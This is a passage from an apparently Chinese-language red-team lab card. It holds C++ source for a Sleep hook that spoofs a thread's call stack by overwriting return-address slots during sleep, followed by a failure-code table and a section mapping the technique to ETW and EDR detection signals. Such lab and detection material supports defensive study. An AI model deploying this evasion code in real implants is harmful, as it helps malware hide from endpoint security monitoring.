        interval.QuadPart = 0;  // 0 间隔：不长时间等待
    } else {
        // 负值表示相对时间，单位 100 ns；Sleep 毫秒换算为 ms * 10000
        interval.QuadPart = -static_cast<LONGLONG>(ms) * 10000LL;
    }
    LONG st = g_pfnNtDelay(FALSE, &interval);  // Alertable=FALSE，普通内核等待
    if (elapsedMs) *elapsedMs = GetTickCount64() - start;
    return st;
}
// failInHook：记录 hook 内校验失败状态与短码/原因，并写一条 spoof.reject 日志；无写槽副作用。
static void failInHook(int code, const char* shortCode, const std::string& detail) {
    InterlockedExchange(&g_hookStatus, code);
    std::snprintf(g_hookError, sizeof(g_hookError), "%s: %s", shortCode, detail.c_str());
    emitLog(3, "ERROR", "spoof.reject", code, "stack spoof rejected before write", g_hookError);
}
// HookedSleep：替换 kernel32/kernelbase!Sleep 的回调，签名与 Sleep 一致（WINAPI void(DWORD)）。
// 正常路径：设目标/resume 检查 -> RtlCaptureContext -> 定位并加密保存返回槽 -> 替换 ->
// NtDelayExecution 等待 -> 逆序恢复返回槽 -> 输出日志 -> RtlRestoreContext 恢复寄存器返回调用者。
// 失败分支：非目标线程/未武装/重入仅等待；校验失败不写槽、记 spoof.reject、等待后正常返回。
NOINLINE VOID WINAPI HookedSleep(DWORD ms) {
    // 非目标工作线程（CRT、第三方库等）或 hook 未武装：直接转交 NtDelayExecution，不改写其栈
    if (GetCurrentThreadId() != g_targetTid || InterlockedCompareExchange(&g_hookArmed, 0, 0) == 0) {
        doDelay(ms);
        return;
    }
    // 同线程重入保护：Busy=1 时说明已处于一次伪装窗口，直接等待，避免覆盖尚未恢复的槽
    if (InterlockedCompareExchange(&g_hookBusy, 1, 0) != 0) {
        doDelay(ms);
        return;
    }
    // 先保存真实上下文；捕获的 Rip 为 RtlCaptureContext 返回点，Rsp/Rbp 供帧链回溯与恢复使用
    CONTEXT saved{};
    RtlCaptureContext(&saved);
    // 从 RtlRestoreContext 恢复后，执行流回到 RtlCaptureContext 返回点；g_resumePhase=1 表示恢复完成
    if (InterlockedCompareExchange(&g_resumePhase, 0, 1) == 1) {
        InterlockedExchange(&g_hookBusy, 0);  // 释放重入锁
        return;                               // 正常 epilog 用恢复后的 RBP/RSP 返回原调用者
    }
    g_savedCtx = saved;  // 保存上下文供唤醒后的 RtlRestoreContext 使用
    uintptr_t ownSlot = reinterpret_cast<uintptr_t>(_AddressOfReturnAddress());
    uintptr_t ownRet = reinterpret_cast<uintptr_t>(_ReturnAddress());
    uintptr_t slots[kMaxSealedSlots] = {};
    DWORD slotCount = 0;
    DWORD retSlotCount = 0;
    try {
        // 定位当前帧及上层返回地址槽；/O2 缺帧指针、只读栈页或展开不一致会在此抛 E_VERIFY
        locateReturnSlots(&saved, ownSlot, ownRet, g_spoofDepth, slots, slotCount);
        retSlotCount = slotCount;
        // 非零伪返回地址：计算合法帧展开后的终止槽并追加为最后一个替换槽（写 0）
        if (g_fakeMode != FakeMode::Zero) {
            uintptr_t termSlot = 0;
            if (!computeFakeTerminationSlot(g_fakeRetAddr, ownSlot, termSlot))
                throw CardError(3, "E_VERIFY", "cannot compute fake frame termination slot");
            bool duplicate = false;
            for (DWORD i = 0; i < slotCount; ++i) if (slots[i] == termSlot) duplicate = true;
            if (!duplicate) {
                if (slotCount >= kMaxSealedSlots)
                    throw CardError(3, "E_VERIFY", "sealed slot capacity exceeded");
                slots[slotCount++] = termSlot;
            }
        }
        // 逐槽读取原始返回地址并立即加密入缓冲；不保留任何明文局部数组
        for (DWORD i = 0; i < slotCount; ++i) {
            uint64_t orig = *reinterpret_cast<volatile uint64_t*>(slots[i]);
            if (i < retSlotCount && !isExecutableImageAddress(orig))
                throw CardError(3, "E_VERIFY", "return address slot value not in executable image");
            sealAddress(static_cast<uint32_t>(i), slots[i], orig);
            orig = 0;  // 清除局部明文（优化后可能保留在寄存器，但不再使用）
        }
        // 写槽前输出一条计划日志；写槽后直到恢复前不做堆分配或日志输出
        char beginMsg[192];
        std::snprintf(beginMsg, sizeof(beginMsg),
                      "spoof slots armed: slots=%lu depth=%lu fake=%s",
                      static_cast<unsigned long>(slotCount), static_cast<unsigned long>(g_spoofDepth),
                      g_fakeMode == FakeMode::Zero ? "zero" : "frame");
        emitLog(1, "INFO", "spoof.begin", 0, beginMsg, nullptr,
                static_cast<long long>(slotCount * sizeof(uintptr_t)));
    } catch (const CardError& e) {
        // 校验失败：未写任何槽；清理半形成的密封记录，转交等待后正常返回
        failInHook(e.code, e.shortCode, e.detail);
        clearSealedBuffer();
        doDelay(ms);
        InterlockedExchange(&g_hookBusy, 0);
        return;
    } catch (...) {
        failInHook(2, "E_INTERNAL", "unexpected exception before stack write");
        clearSealedBuffer();
        doDelay(ms);
        InterlockedExchange(&g_hookBusy, 0);
        return;
    }
    // 以下为不抛异常路径：写槽 -> 等待 -> 逆序恢复 -> 上下文恢复
    uint64_t fakeValue = (g_fakeMode == FakeMode::Zero) ? 0 : g_fakeRetAddr;
    for (DWORD i = 0; i < slotCount; ++i) {
        uint64_t value = (i == 0) ? fakeValue : 0;  // 首槽 0/伪合法帧，其余上溯槽与终止槽写 0
        InterlockedExchange64(reinterpret_cast<volatile LONG64*>(slots[i]), static_cast<LONG64>(value));
        g_writtenValues[i] = value;  // 供恢复时核对旧值确为写入值
    }
    InterlockedExchange(&g_sealedCount, static_cast<LONG>(slotCount));
    InterlockedExchange(&g_writtenCount, static_cast<LONG>(slotCount));
    MemoryBarrier();  // 确保所有槽写入对所有核可见后再进入睡眠窗口
    ULONGLONG elapsed = 0;
    LONG delayStatus = doDelay(ms, &elapsed);  // 睡眠窗口：线程栈返回地址处于替换状态
    uint32_t mismatches = 0;
    if (!restoreReturnSlots(mismatches)) {
        // 不可恢复的恢复失败：无法安全 ret 回调用者，记日志后终止自有靶场进程兜底
        emitLog(3, "ERROR", "restore.fail", 3,
                "sealed slot restore failed; terminating lab process", "E_VERIFY: unseal failed");
        TerminateProcess(GetCurrentProcess(), 3);
        return;
    }
    if (mismatches) InterlockedExchange(&g_hookStatus, 3);  // 槽在窗口内被外部修改：标记校验失败
    char retMsg[160];
    std::snprintf(retMsg, sizeof(retMsg), "sleep returned: status=0x%08lx",
                  static_cast<unsigned long>(delayStatus));
    emitLog(1, "INFO", "sleep.return", mismatches ? 3 : 0, retMsg, nullptr, -1,
            static_cast<long long>(elapsed));
    emitLog(1, "INFO", "slots.restored", mismatches ? 3 : 0,
            "return address slots restored in reverse order",
            mismatches ? "E_VERIFY: restored value mismatch" : nullptr,
            static_cast<long long>(slotCount * sizeof(uintptr_t)));
    // 恢复寄存器：RtlRestoreContext 用保存的 CONTEXT 恢复全部寄存器并回到 RtlCaptureContext 之后；
    // 该返回点检测 g_resumePhase=1，清 busy 后由正常 epilog 返回原始调用者。
    InterlockedExchange(&g_resumePhase, 1);
    g_pfnRtlRestore(&g_savedCtx, nullptr);
    // 正常不回到这里；若异常返回则释放 busy 作为兜底
    InterlockedExchange(&g_hookBusy, 0);
}
```

条件：见卡头前提；本段另需 `HookedSleep` 由 `installSleepHook` 安装到当前进程的 `Sleep` 入口，`g_pfnNtDelay`/`g_pfnRtlRestore` 已在正式流程中解析，`g_targetTid` 已由工作线程登记，且 CET `UserShadowStack` 未启用。
检测/噪声：睡眠窗口内 `Sleep` 调用栈变为 `ntdll!NtDelayExecution → HookedSleep → 0（或 BaseThreadInitThunk/RtlUserThreadStart 帧 → 0）`；`spoof.begin`/`sleep.return`/`slots.restored` 为程序自产日志；`NtDelayExecution` 为正常系统调用，日志不含绝对地址与栈内容。

### 12. spoofsleep.cpp 第 12/13 段：CET 查询、只读帧探测、工作线程与自检流程

本段查询用户态影子栈策略 `ShadowStackPolicy`（`ProcessUserShadowStackPolicy`，枚举值 18，`UserShadowStack` 为 `Flags` 位 0），提供只读的 `selftestFrameProbe`（在当前线程调用 `locateReturnSlots` 但不写槽，验证 `/Od /Oy-` 帧指针与可写栈页），并定义工作线程 `workerProc` 与 `--selftest` 流程：合并配置后依次输出 CET、伪返回点、Sleep 目标模块、帧指针探测与 `selftest ok` 摘要，不安装 hook、不创建线程、不写栈。

```cpp
// spoofsleep.cpp 第 12/13 段：CET 查询、只读帧探测、工作线程与自检流程
// ShadowStackPolicy：GetProcessMitigationPolicy(ProcessUserShadowStackPolicy=18) 的 4 字节位域视图；
// Flags 位 0（UserShadowStack）置位表示硬件影子栈生效，改写普通栈返回地址会在 ret 触发 #CP。
struct ShadowStackPolicy {
    DWORD Flags;
};
// queryUserShadowStack：查询当前进程用户态影子栈策略并记 cet.check；返回 true 表示 UserShadowStack 生效。
// 查询 API 失败（旧系统/策略不可用）只记 WARN 并返回 false，后续正式流程仍需实际运行验证。
static bool queryUserShadowStack() {
    ShadowStackPolicy pol{};
    // 18 为 SDK 10.0.22621 的 ProcessUserShadowStackPolicy 枚举值，按数值转换兼容旧头文件
    BOOL ok = GetProcessMitigationPolicy(GetCurrentProcess(),
                                         static_cast<PROCESS_MITIGATION_POLICY>(18),
                                         &pol, sizeof(pol));
    if (!ok) {
        emitLog(2, "WARN", "cet.check", 0,
                "GetProcessMitigationPolicy(UserShadowStack) unavailable", winErr(GetLastError()).c_str());
        return false;
    }
    bool on = (pol.Flags & 1u) != 0;  // 位 0 为 UserShadowStack
    emitLog(1, "INFO", "cet.check", 0, on ? "UserShadowStack=1" : "UserShadowStack=0");
    return on;
}
// selftestFrameProbe：在当前线程只读验证帧指针槽定位与 RtlVirtualUnwind 复核；
// 返回 true 表示 /Od /Oy-、栈页可写与展开一致均通过；异常统一吞掉返回 false（不写任何槽）。
NOINLINE static bool selftestFrameProbe() {
    CONTEXT ctx{};
    RtlCaptureContext(&ctx);  // 捕获当前线程上下文，仅用于探测
    uintptr_t ownSlot = reinterpret_cast<uintptr_t>(_AddressOfReturnAddress());
    uintptr_t ownRet = reinterpret_cast<uintptr_t>(_ReturnAddress());
    try {
        uintptr_t slots[kMaxSealedSlots] = {};
        DWORD count = 0;
        locateReturnSlots(&ctx, ownSlot, ownRet, 1, slots, count);  // depth=1 只校验当前槽，不写
        return count == 1;
    } catch (...) {
        return false;
    }
}
// workerProc：演示工作线程；先登记自身 TID 供 HookedSleep 过滤，再调用被 hook 的 Sleep，
// 返回后置完成事件。若被伪装失败，HookedSleep 会转交 NtDelayExecution 后正常返回，线程仍会置事件。
static DWORD WINAPI workerProc(LPVOID) {
    g_targetTid = GetCurrentThreadId();  // 只有该线程的 Sleep 会改写自身返回地址
    Sleep(g_sleepMs);                    // 进入 HookedSleep，睡眠窗口内返回地址槽被替换
    if (g_workerDone) SetEvent(g_workerDone);
    return 0;
}
// runSelftest：--selftest 只读流程；失败抛 CardError（E_VERIFY/E_ARG 等），成功打印摘要并返回 0。
static int runSelftest(Options& o) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only stack spoof self-check");
    bool cet = queryUserShadowStack();
    FakeMode mode = FakeMode::Zero;
    uint64_t fakeAddr = 0;
    std::string fakeDesc;
    resolveFakeTarget(o.fakeSpec, mode, fakeAddr, fakeDesc);  // 验证伪返回点解析（不写槽）
    emitLog(1, "INFO", "fake.target", 0,
            "fake return target: " + fakeDesc + (mode == FakeMode::Zero ? " (zero truncation)" : ""));
    resolveNtdllFunctions();  // 验证 NtDelayExecution 与 RtlRestoreContext 导出
    PVOID sleepTarget = resolveSleepTarget();
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(reinterpret_cast<uintptr_t>(sleepTarget), modName, rva))
        throw CardError(3, "E_VERIFY", "cannot describe Sleep target");
    char resMsg[192];
    std::snprintf(resMsg, sizeof(resMsg),
                  "Sleep target resolved: module=%s rva=0x%llx (hook not installed)",
                  modName.c_str(), static_cast<unsigned long long>(rva));
    emitLog(1, "INFO", "hook.resolve", 0, resMsg);
    if (!selftestFrameProbe())
        throw CardError(3, "E_VERIFY", "frame pointer probe failed (build with /Od /Oy-)");
    emitLog(1, "INFO", "frame.probe", 0, "frame pointer chain and writable return slot verified");
    const char* fakeModeText = (o.fakeSpec == "zero") ? "zero" : (o.fakeSpec == "auto") ? "auto" : "explicit";
    std::printf("selftest ok: sleep_ms=%lu spoof_depth=%lu fake=%s cet=%d frame_ptr=1 stack_writable=1\n",
                static_cast<unsigned long>(o.sleepMs), static_cast<unsigned long>(o.spoofDepth),
                fakeModeText, cet ? 1 : 0);
    emitLog(1, "INFO", "selftest.ok", 0, "selftest passed; no hook installed, no stack write");
    return 0;
}
```

条件：见卡头前提；`--selftest` 另需当前线程栈页可写且构建保留帧指针；工作线程仅在正式流程创建，需 `g_workerDone` 事件与 `g_sleepMs` 已初始化；CET 查询依赖 Windows 10/11 的 `GetProcessMitigationPolicy`。
检测/噪声：`--selftest` 不安装 hook、不创建线程、不写栈，仅读取模块/策略信息并输出 `stdout` 摘要与 `stderr` 日志；`workerProc` 自身会形成一次线程创建/退出与 `NtDelayExecution` 等待记录，属正常测试线程行为。

### 13. spoofsleep.cpp 第 13/13 段：正式流程、资源守卫、main 与退出码兜底

本段实现 `ResourceGuard`（异常路径自动卸载 hook、等待并关闭工作线程、关闭事件）、`runFormal`（CET 拒绝、伪返回点解析、ntdll 导出解析、帧探测、加密密钥派生、安装 hook、启动工作线程、等待完成事件、卸载 hook 与结果归并）以及 `main`（四层配置加载、`--help`/`--selftest` 分流、分层异常转 `fatal` 日志与退出码 0–4）。本段末尾关闭第 1 段打开的匿名命名空间，随后定义 `main`。

```cpp
// spoofsleep.cpp 第 13/13 段：正式流程、资源守卫、main 与退出码兜底
// ResourceGuard：RAII 清理守卫；析构时解武装 hook、尝试卸载、等待工作线程 5 秒并关闭线程/事件句柄。
// 正常路径在手动清理后把 hookInstalled 置 false 并清空 thread，避免重复操作；析构不抛异常。
struct ResourceGuard {
    HANDLE thread = nullptr;
    HANDLE doneEvent = nullptr;
    bool hookInstalled = false;
    ~ResourceGuard() {
        InterlockedExchange(&g_hookArmed, 0);  // 先停武装，避免清理期间新进入的 Sleep 改写栈
        if (hookInstalled) {
            try {
                removeSleepHook();
            } catch (...) {
                emitLog(2, "WARN", "cleanup.warn", 2, "hook removal failed in guard");
            }
        }
        if (thread) {
            WaitForSingleObject(thread, 5000);  // 给工作线程收束时间，避免句柄关闭后仍悬空
            CloseHandle(thread);
            thread = nullptr;
        }
        if (doneEvent) {
            CloseHandle(doneEvent);
            doneEvent = nullptr;
        }
        g_workerDone = nullptr;
    }
};
// runFormal：正式模式主流程；返回 0 表示完整伪装与恢复成功，非 0 为 D02 退出码（通常 2/3/4）。
// 异常分支：CET 拒绝、伪返回点非法、帧探测失败或等待超时抛 CardError；守卫负责清理资源。
static int runFormal(Options& o) {
    // 1) CET 影子栈护栏：启用时改写返回地址会在 ret 触发 #CP，在安装 hook 前拒绝
    if (queryUserShadowStack()) {
        emitLog(3, "ERROR", "cet.reject", 3,
                "UserShadowStack enabled; refusing formal stack spoof",
                "E_VERIFY: CET shadow stack would fault on ret");
        return 3;
    }
    // 2) 解析并校验伪返回点；zero 不访问系统函数体，auto/HEX 需通过 .pdata 与模块校验
    FakeMode mode = FakeMode::Zero;
    uint64_t fakeAddr = 0;
    std::string fakeDesc;
    resolveFakeTarget(o.fakeSpec, mode, fakeAddr, fakeDesc);
    g_fakeMode = mode;
    g_fakeRetAddr = fakeAddr;
    emitLog(1, "INFO", "fake.target", 0,
            "fake return target: " + fakeDesc + (mode == FakeMode::Zero ? " (zero truncation)" : ""));
    // 3) 解析未挂钩的 ntdll 导出与 Sleep 实际入口，并核对模块位于 System32
    resolveNtdllFunctions();
    PVOID sleepTarget = resolveSleepTarget();
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(reinterpret_cast<uintptr_t>(sleepTarget), modName, rva))
        throw CardError(3, "E_VERIFY", "cannot describe Sleep target");
    char resMsg[192];
    std::snprintf(resMsg, sizeof(resMsg),
                  "Sleep target resolved: module=%s rva=0x%llx", modName.c_str(),
                  static_cast<unsigned long long>(rva));
    emitLog(1, "INFO", "hook.resolve", 0, resMsg);
    // 4) 安装 hook 前先做只读帧探测，尽早暴露 /O2 省略帧指针或不可写栈页问题
    if (!selftestFrameProbe())
        throw CardError(3, "E_VERIFY", "frame pointer probe failed (build with /Od /Oy-)");
    emitLog(1, "INFO", "frame.probe", 0, "frame pointer chain and writable return slot verified");
    // 5) 写入最终配置、派生运行时密钥并创建完成事件
    g_sleepMs = o.sleepMs;
    g_spoofDepth = o.spoofDepth;
    deriveRuntimeKey();
    ResourceGuard guard;
    guard.doneEvent = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    if (!guard.doneEvent) throw CardError(2, "E_INTERNAL", "CreateEventW(done) failed");
    g_workerDone = guard.doneEvent;
    // 重置上一轮状态，避免残留 status/busy/resume 标记影响本轮
    InterlockedExchange(&g_hookStatus, 0);
    InterlockedExchange(&g_hookBusy, 0);
    InterlockedExchange(&g_resumePhase, 0);
    InterlockedExchange(&g_hookArmed, 0);
    g_targetTid = 0;
    g_hookError[0] = '\0';
    // 6) 安装 Sleep inline hook 并创建唯一工作线程；armed 置位后该线程的 Sleep 进入伪装
    installSleepHook(sleepTarget, reinterpret_cast<PVOID>(&HookedSleep));
    guard.hookInstalled = true;
    InterlockedExchange(&g_hookArmed, 1);
    guard.thread = CreateThread(nullptr, 0, workerProc, nullptr, 0, nullptr);
    if (!guard.thread) {
        DWORD e = GetLastError();
        InterlockedExchange(&g_hookArmed, 0);
        removeSleepHook();
        guard.hookInstalled = false;
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw CardError(4, "E_PERM", "CreateThread denied: " + winErr(e));
        throw CardError(2, "E_INTERNAL", "CreateThread failed: " + winErr(e));
    }
    // 7) 等待工作线程完成事件（sleep_ms + 15 秒调度余量）；超时交给守卫清理并退出 2
    DWORD timeoutMs = o.sleepMs + 15000;
    DWORD wr = WaitForSingleObject(guard.doneEvent, timeoutMs);
    if (wr != WAIT_OBJECT_0) {
        InterlockedExchange(&g_hookArmed, 0);
        throw CardError(2, "E_TIMEOUT", "worker did not finish within timeout");
    }
    // 8) 回收线程句柄、停止武装并卸载 hook；卸载失败只记 WARN，不改变已完成的恢复结果
    WaitForSingleObject(guard.thread, 5000);
    CloseHandle(guard.thread);
    guard.thread = nullptr;
    InterlockedExchange(&g_hookArmed, 0);
    guard.hookInstalled = false;
    if (!removeSleepHook())
        emitLog(2, "WARN", "hook.remove", 2, "Sleep hook removal reported failure");
    // 9) 读取 hook 内设置的校验状态；非 0 时按失败退出码返回并记 spoof.fail
    LONG st = InterlockedCompareExchange(&g_hookStatus, 0, 0);
    if (st != 0) {
        emitLog(3, "ERROR", "spoof.fail", static_cast<int>(st),
                "stack spoof hook reported failure",
                g_hookError[0] ? g_hookError : "E_VERIFY: hook rejected");
        clearSealedBuffer();
        SecureZeroMemory(&g_keySeed, sizeof(g_keySeed));
        return static_cast<int>(st);
    }
    emitLog(1, "INFO", "spoof.ok", 0,
            "sleep window completed; return slots and registers restored; hook removed");
    clearSealedBuffer();
    SecureZeroMemory(&g_keySeed, sizeof(g_keySeed));
    return 0;
}

}  // namespace

// main：程序入口；在匿名命名空间之外保证外部链接。依次处理 x64 检查、默认值、命令行、--help、
// 四层配置合并、--selftest/正式模式分流；CardError 原样保留退出码与短码，其他异常归 E_INTERNAL(2)。
int main(int argc, char** argv) {
    try {
#ifndef _WIN64
        throw CardError(3, "E_VERIFY", "x64 build required");
#endif
        Options o;
        initDefaults(o);
        parseArgs(argc, argv, o);  // 未知参数/缺值抛 E_ARG
        if (o.help) {
            usage();
            return 0;
        }
        loadConfig(o);  // 四层合并与最终校验；失败按 1/2/3/4 抛 CardError
        if (o.selftest) return runSelftest(o);
        return runFormal(o);
    } catch (const CardError& e) {
        // 受控错误：保留 code 与「shortCode: detail」，写 fatal 后返回对应退出码
        emitLog(3, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常归 E_INTERNAL(2)，不泄漏栈内容或绝对地址
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常同样归 E_INTERNAL(2)
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；正式流程仅在隔离靶场自有进程运行，CET `UserShadowStack` 必须未启用；工作线程等待上限为 `sleep_ms + 15000` 毫秒；`ResourceGuard` 析构尽力卸载 hook 与关闭句柄，进程崩溃/终止时由隔离靶场快照兜底。
检测/噪声：正常路径产生 `hook.installed`、`spoof.begin`、`sleep.return`、`slots.restored`、`spoof.ok`、`hook.removed` 与一次工作线程创建/退出；`runFormal` 不再重复打印绝对地址，`fatal`/`spoof.fail` 只含短码与原因；`--help` 与 `--selftest` 不创建线程、不安装 hook。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不合并配置、不查询 CET、不安装 hook、不创建线程 | 0 | `E_OK` |
| `--selftest` 通过 | 四层配置合并、`cet.check`、解析伪返回点与 `Sleep` 目标、`selftestFrameProbe` 只读核对当前线程帧指针链与可写返回地址槽，输出 `selftest.ok`；不安装 hook、不创建线程、不写任何栈槽 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正式模式正常执行 | `hook.resolve` → `frame.probe` → `hook.installed` → `CreateThread` → `workerProc` 调用 `Sleep` 进入 `HookedSleep` → `spoof.begin` → 写槽并 `NtDelayExecution` 等待 → `sleep.return`/`slots.restored` → 逆序恢复槽与 `RtlRestoreContext` 返回调用者 → 卸载 hook → `spoof.ok` | 0 | `E_OK`（`spoof.ok`） |
| CET `ProcessUserShadowStackPolicy` 的 `UserShadowStack` 已启用 | 正式流程在安装 hook 前记 `cet.reject` 并拒绝，不改写栈；`--selftest` 只报告 `cet.check` 结果，不因 CET 拒绝 | 3 | `E_VERIFY`（`cet.reject`） |
| 未知参数/缺值、`--sleep-ms` 超出 1–300000、`--spoof-depth` 超出 1–4、`--log-level` 非枚举、`fake_ret_addr` 非 `auto`/`zero`/合法 `0xHEX` | 参数或最终校验失败，不安装 hook、不创建线程 | 1 | `E_ARG`（`fatal`） |
| `--config`/`CSKF_CONFIG` 显式指定的文件不存在、路径为空或超过 260 字符 | 不继续合并；默认路径缺失只记 WARN 并跳过文件层 | 1 | `E_ARG`（`fatal`） |
| 配置文件读取被拒绝 | 不继续合并 | 4 | `E_PERM`（`fatal`） |
| JSON 语法错误、BOM、非 UTF-8、重复键、嵌套对象/数组、顶层非对象、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符、数值超出 uint32、环境变量数值解析失败 | 校验失败 | 3 | `E_VERIFY`（`fatal`） |
| 未知 JSON 字段 | 忽略并只记一次计数 WARN，不打印字段名与值 | 0（正常继续） | `config.unknown`（WARN） |
| `/O2` 省略帧指针、`slot0 != RBP+8`、`RtlVirtualUnwind` 复算不符、父帧链 `prev` 非递增/未对齐/越界或指向不可写栈槽 | 在写任何槽前拒绝；hook 内记 `spoof.reject` 后等待并正常返回，正式流程汇总为 `spoof.fail` | 3 | `E_VERIFY`（`spoof.reject`/`spoof.fail`） |
| 返回地址槽位于只读/`PAGE_NOACCESS`/`PAGE_GUARD` 栈页、未提交区域或跨页属性不符 | 不调用 `VirtualProtect` 强改栈页，拒绝并返回 | 3 | `E_VERIFY`（`spoof.reject`/`spoof.fail`） |
| `auto`/`0xHEX` 伪返回点无法解析、落点不在 System32 `kernel32`/`kernelbase`/`ntdll` 可执行映像的函数体内，或终止槽超过容量 | 不写任何槽；正式流程在安装前解析失败时直接 `fatal`，hook 内失败记 `spoof.reject` | 3 | `E_VERIFY`（`fake.target`/`spoof.reject`/`fatal`） |
| `Sleep` 目标解析失败、模块不在 System32 或短名非 `kernel32.dll`/`kernelbase.dll`、`ntdll` 导出缺失 | 不安装 hook | 3 | `E_VERIFY`（`fatal`） |
| `Sleep` 入口 `VirtualProtect(RX→RWX)` 被拒、`CreateEventW`/`CreateThread` 被拒 | 回滚已安装 hook 与句柄，不进入伪装窗口；拒绝访问归 `E_PERM`，其余归 `E_INTERNAL` | 4 或 2 | `E_PERM` / `E_INTERNAL`（`fatal`） |
| 等待工作线程超时（`sleep_ms + 15000` ms 余量） | `ResourceGuard` 停止武装、卸载 hook、关闭句柄与事件；返回超时 | 2 | `E_TIMEOUT`（`spoof.fail`/`fatal`） |
| 睡眠窗口内返回地址槽被外部改写，恢复读回旧值不等于写入的伪值 | 仍逆序写回原值，但 `mismatches` 置位并令该次运行判失败 | 3 | `E_VERIFY`（`sleep.return`/`slots.restored`/`spoof.fail`） |
| 加密封槽标签/使用标记损坏，`restoreReturnSlots` 返回 false | 无法安全 `ret` 回调用者，记 `restore.fail` 后 `TerminateProcess(GetCurrentProcess(), 3)` 终止自有靶场进程 | 进程终止码 3（无正常退出路径） | `restore.fail`（`E_VERIFY`） |
| `Sleep` hook 卸载时原字节核对或页保护恢复失败 | 不影响已完成的栈与寄存器恢复，记 WARN；进程退出后地址空间销毁 | 0（已成功恢复时） | `hook.removed`/`hook.remove`/`cleanup.warn`（WARN） |
| 写槽后发生未预期异常或进程被外部调试器/CET 中止 | 不尝试在损坏栈上继续返回；由隔离靶场结束进程并恢复快照，`fatal`/`restore.fail` 保留最后自产日志 | 2/3 或进程终止 | `fatal`/`restore.fail` |

## 对应检测观测

以下观测点依据库内 [调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md) 第 1–4 节、[睡眠混淆与内存加密：检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md) 第 1–5 节与 [来源说明：开源红队工具手册](../../../../参考资料/来源说明/红队与对抗/开源红队工具手册.md) 的 ThreadStackSpoofer 条目整理，回填 R-C2X-215 清单行的观测项；事件号、字段名与采集前提随 Windows build、Sysmon 与 ETW 配置变化，具体规则名与阈值**写卡时回填**。证据状态：`文档核对`，未在实机运行本卡，未采集 ETW/Sysmon 事件或内存快照。

- **睡眠窗口内栈返回地址被清零或指向不匹配帧、回溯在 `Sleep`/`NtDelayExecution` 帧之上断链**：工作线程进入 `NtDelayExecution` 后，正常期望的用户栈形如 `ntdll!NtDelayExecution` → `kernelbase!Sleep`/`kernelbase!SleepEx` → 发起线程的业务函数 → 线程启动帧；本卡在 `Sleep` 入口直接跳到 `HookedSleep`，因此采样栈的上层真实帧只剩 `HookedSleep`（自有 `spoofsleep.exe` 模块内），其返回地址槽已被替换。`fake_ret_addr=zero` 时该槽为 `0`，栈展开在 `HookedSleep` 之后立即终止；`auto`/`0xHEX` 时首槽指向 `kernel32`/`kernelbase!BaseThreadInitThunk+δ`（回退 `ntdll!RtlUserThreadStart+δ`）函数体内合法返回点，终止槽再写 `0`，于是栈显示「`NtDelayExecution` → `HookedSleep` → 系统线程启动帧 → `0`」而缺少真实的 `workerProc` 及其调用者；`spoof_depth>1` 时上层更多帧同样被写 `0`，表现为栈深度明显短于创建线程时的调用路径。可采源包括：ETW StackWalk（`{def2fe46-7bd6-4b80-bd94-f57fe20d0ce3}` 事件类型 32，须开启栈采集属性）、ETW-TI `Microsoft-Windows-Threat-Intelligence`（`{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）`NtDelayExecution` 事件附带的栈（依版本与消费权限）、EDR 用户栈采样、调试器/`DbgHelp` 或 `Process Hacker` 类工具的线程 `WaitReason=DelayExecution` 栈视图。判据：对采到的每个 `Rip` 用 `RtlLookupFunctionEntry`/`RtlVirtualUnwind` 复算，检查 `NtDelayExecution`/`Sleep` 之后的调用者链是否以 `0` 提前终止、栈上是否出现清零的 8 字节返回地址槽、伪帧 `BaseThreadInitThunk`/`RtlUserThreadStart` 与该线程 `CreateThread` 记录的起始地址及真实调用关系是否矛盾（本卡工作线程真实起始函数是 `workerProc`），以及同一线程在窗口外再次采样时栈是否恢复原长。误报/盲区：采样必须落在睡眠窗口内；普通线程栈上本来也可能有 0 值或 JIT 私有帧，单次样本不足以定性，应与线程创建记录、重复采样和其他遥测联合判断；`RtlVirtualUnwind` 对自有 EXE 帧依赖其 `.pdata`，符号缺失时只能得到模块内偏移。
- **`Sleep` 入口 inline hook 的字节与页属性异常**：本卡把 `kernel32!Sleep`（常转发到 `kernelbase!Sleep`）入口前 13 字节改写为 `49 BA <imm64> 41 FF E2`（`mov r10, imm64; jmp r10`），目标为自有 `spoofsleep.exe!HookedSleep`，并把该 `MEM_IMAGE` 代码页经 `VirtualProtect` 从 `RX` 改为 `RWX`、写入后再改回 `RX`，在映像中形成修改后的私有页；hook 从 `hook.installed` 持续到进程结束或 `hook.removed`，期间内存字节与磁盘 `kernel32.dll`/`kernelbase.dll` 不一致。Sysmon 没有“内存保护被改”或“代码页被写”的事件，本卡自身也不产生 Sysmon EID 7/8/10 或 EID 3；可观测面为 ETW-TI `NtProtectVirtualMemory`（记录目标区域、新保护与发起线程，需专用消费方）、ETW `Microsoft-Windows-Kernel-Memory`/内核回调（依版本）、`VirtualQuery` 页保护轮询与 PE 内存—磁盘字节比对、内存扫描/EDR 用户态钩子完整性检查（检查系统 DLL 入口是否被 inline hook 或跳到非系统模块）。判据：系统模块 `Sleep` 函数体入口出现 `mov r10, imm64; jmp r10` 或其它非编译器 prolog 跳转；入口页被改为可写/执行或映像内出现 `MEM_PRIVATE` 修改页；调用 `NtDelayExecution` 的栈帧来自非 `kernelbase!Sleep` 的模块（本卡为 `spoofsleep.exe!HookedSleep`）。误报/盲区：安全产品自身、调试器与热补丁也可能改系统代码页，需结合目标进程、修改页来源与调用栈；hook 在进程退出即消失，若在未运行/已修复窗口扫描则不可见。
